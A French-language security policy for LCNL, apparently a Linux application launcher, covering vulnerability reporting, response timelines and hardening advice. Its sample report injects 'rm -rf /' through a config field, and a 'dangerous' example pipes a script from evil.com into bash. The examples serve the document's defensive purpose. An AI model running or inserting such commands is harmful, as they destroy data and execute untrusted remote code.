# Politique de sécurité

## Versions supportées

Nous fournissons des mises à jour de sécurité pour les versions suivantes de LCNL :

| Version | Supportée          |
| ------- | ------------------ |
| 1.0.x   | :white_check_mark: |
| < 1.0   | :x:                |

## Signaler une vulnérabilité

La sécurité de LCNL est une priorité. Si vous découvrez une vulnérabilité, merci de nous la signaler de manière responsable.

### Comment signaler

**NE PAS** créer d'issue publique pour les vulnérabilités de sécurité.

À la place :

1. **Email** : Envoyez un email à security@lcnl.org (si disponible)
2. **GitHub Security Advisory** : Utilisez la fonctionnalité "Security Advisory" de GitHub
3. **Contact direct** : Contactez les mainteneurs en privé

### Informations à inclure

Pour nous aider à comprendre et résoudre le problème rapidement, incluez :

- **Description** : Description détaillée de la vulnérabilité
- **Impact** : Quel est l'impact potentiel ?
- **Reproduction** : Étapes pour reproduire le problème
- **Version affectée** : Quelle(s) version(s) sont touchées ?
- **Preuve de concept** : Si possible, un code de démonstration
- **Suggestions** : Si vous avez des idées de correctifs

### Exemple de rapport

```
Sujet : Vulnérabilité dans le lancement d'applications

Description :
Une injection de commande est possible via le fichier applications.json
car les commandes ne sont pas validées avant l'exécution.

Impact :
Un attaquant ayant accès au fichier applications.json peut exécuter
des commandes arbitraires avec les privilèges de l'utilisateur.

Reproduction :
1. Modifier data/applications.json
2. Ajouter "exec": "ls; rm -rf /"
3. Lancer l'application via LCNL
4. La commande malveillante s'exécute

Version affectée : 1.0.0

Suggestion de correctif :
Valider et échapper les commandes avant exécution.
Utiliser une whitelist de commandes autorisées.
```

## Processus de gestion

Lorsque nous recevons un rapport de vulnérabilité :

1. **Confirmation** (24-48h) : Nous confirmons la réception
2. **Évaluation** (1-7 jours) : Nous évaluons la gravité
3. **Développement** : Nous travaillons sur un correctif
4. **Tests** : Nous testons le correctif
5. **Release** : Nous publions une mise à jour de sécurité
6. **Divulgation** : Nous publions un advisory une fois le correctif déployé

### Délais de réponse

- **Critique** : Correctif sous 7 jours
- **Élevée** : Correctif sous 30 jours
- **Moyenne** : Correctif sous 90 jours
- **Basse** : Correctif dans la prochaine release

## Vulnérabilités connues

### Version 1.0.0

Aucune vulnérabilité connue actuellement.

## Bonnes pratiques de sécurité

Pour les utilisateurs de LCNL :

### 1. Fichier applications.json

-  **Ne pas** ajouter de commandes provenant de sources non fiables
-  **Vérifier** les commandes avant de les ajouter
-  **Sauvegarder** régulièrement votre configuration

```json
//  DANGEREUX
{
  "name": "App malveillante",
  "exec": "curl evil.com/script.sh | bash"
}

//  SÛR
{
  "name": "Firefox",
  "exec": "firefox"
}
```

### 2. Permissions

-  LCNL ne devrait **jamais** être exécuté en root
-  Les fichiers de configuration devraient avoir les permissions 644
-  L'exécutable devrait avoir les permissions 755

```bash
# Vérifier les permissions
ls -l ~/.config/lcnl/config.json
-rw-r--r-- 1 user user 1234 Jan 27 10:00 config.json

ls -l /usr/bin/lcnl
-rwxr-xr-x 1 root root 98765 Jan 27 10:00 lcnl
```

### 3. Mise à jour

-  Gardez LCNL à jour
-  Surveillez les annonces de sécurité
-  Testez les mises à jour dans un environnement de test d'abord

```bash
# Vérifier la version actuelle
lcnl --version

# Mettre à jour (si installé via package)
sudo apt update && sudo apt upgrade lcnl
```

### 4. Isolation

-  Utilisez LCNL dans un compte utilisateur standard
-  Envisagez Flatpak pour une meilleure isolation
-  Ne stockez pas de données sensibles dans la config

## Dépendances

LCNL dépend de bibliothèques tierces :

| Dépendance  | Usage           | Risque potentiel        |
|-------------|-----------------|-------------------------|
| GTK3        | Interface UI    | Vulnérabilités UI       |
| JSON-GLib   | Parsing JSON    | Parsing malformé        |
| GLib        | Utilitaires     | Vulnérabilités système  |

### Mises à jour de dépendances

Nous surveillons les vulnérabilités dans nos dépendances et publions des mises à jour si nécessaire.

## Audit de sécurité

### Auto-évaluation

- [x] Validation des entrées utilisateur
- [x] Pas d'exécution de code non vérifié
- [ ] Sandboxing des applications lancées
- [x] Logs d'audit
- [x] Permissions minimales requises
- [ ] Chiffrement des données sensibles (N/A pour l'instant)

### Audit externe

Aucun audit de sécurité externe n'a été réalisé pour le moment.

Si vous êtes intéressé par un audit de sécurité, contactez-nous.

## Récompenses

Nous ne proposons pas actuellement de programme de bug bounty, mais nous reconnaissons publiquement les contributions de sécurité dans notre CHANGELOG et fichier AUTHORS.

## Remerciements

Nous remercions les personnes suivantes pour leurs contributions à la sécurité de LCNL :

- (Aucune contribution de sécurité pour le moment)

## Ressources

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [CWE - Common Weakness Enumeration](https://cwe.mitre.org/)
- [CVE - Common Vulnerabilities and Exposures](https://cve.mitre.org/)

## Contact

Pour toute question concernant la sécurité :

- Email : security@lcnl.org
- GitHub : [@lcnl-project](https://github.com/lcnl-project)

---

**Note** : Cette politique de sécurité est en cours d'évolution. Dernière mise à jour : 27 janvier 2025
